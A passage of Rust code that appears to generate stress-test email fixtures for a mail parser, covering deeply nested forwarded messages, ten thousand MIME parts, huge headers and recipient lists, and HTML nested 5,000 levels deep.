        let _ = write!(
            messages,
            "\nSubject: level {i}\nContent-Type: message/rfc822\n"
        );
    }
    messages.push_str("\nSubject: innermost\n\nAt the bottom\n");
    s.body(
        "forwarded-200-times",
        "Messages inside each other, 200 levels.",
        messages,
    );
    let mut parts = String::from("Content-Type: multipart/mixed; boundary=b\n\n");
    for i in 0..10_000 {
        let _ = write!(parts, "--b\n\n{i}\n");
    }
    parts.push_str("--b--\n");
    s.body("parts-10000", "Ten thousand parts of a few bytes.", parts);
    let people: Vec<String> = (0..1000)
        .map(|i| format!("\"Guest, No. {i}\" <guest{i}@example.com>"))
        .collect();
    s.add("recipients-1000", "A thousand people in To.", format!("{FROM}{DATE}Message-ID: <recipients-1000@broken.example.org>\nTo: {}\nSubject: recipients-1000\n\nText\n", people.join(",\n ")));
    let ids: Vec<String> = (0..2000)
        .map(|i| format!("<ref{i}@broken.example.org>"))
        .collect();
    s.add("references-2000", "Two thousand references.", format!("{FROM}{DATE}Message-ID: <references-2000@broken.example.org>\nReferences: {}\nSubject: references-2000\n\nText\n", ids.join("\n ")));
    s.add("header-of-one-megabyte", "A single field of a megabyte.", format!("{FROM}{DATE}Message-ID: <header-of-one-megabyte@broken.example.org>\nSubject: header-of-one-megabyte\nX-Large: {}\n\nText\n", "0123456789abcdef".repeat(65_536)));
    s.add("fields-5000", "Five thousand header fields.", format!("{FROM}{DATE}Message-ID: <fields-5000@broken.example.org>\nSubject: fields-5000\n{}\nText\n", (0..5000).map(|i| format!("X-Field-{i}: value\n")).collect::<String>()));
    s.add(
        "subject-very-long",
        "A subject of ten thousand characters, folded.",
        format!(
            "{FROM}{DATE}Message-ID: <subject-very-long@broken.example.org>\nSubject: {}\n\nText\n",
            "a very long subject that goes on and on\n "
                .repeat(250)
                .trim_end()
        ),
    );
    s.html(
        "html-nested-5000-deep",
        "Elements inside each other, 5000 levels.",
        &format!("{}Readable{}", "<div>".repeat(5000), "</div>".repeat(5000)),
    );
}
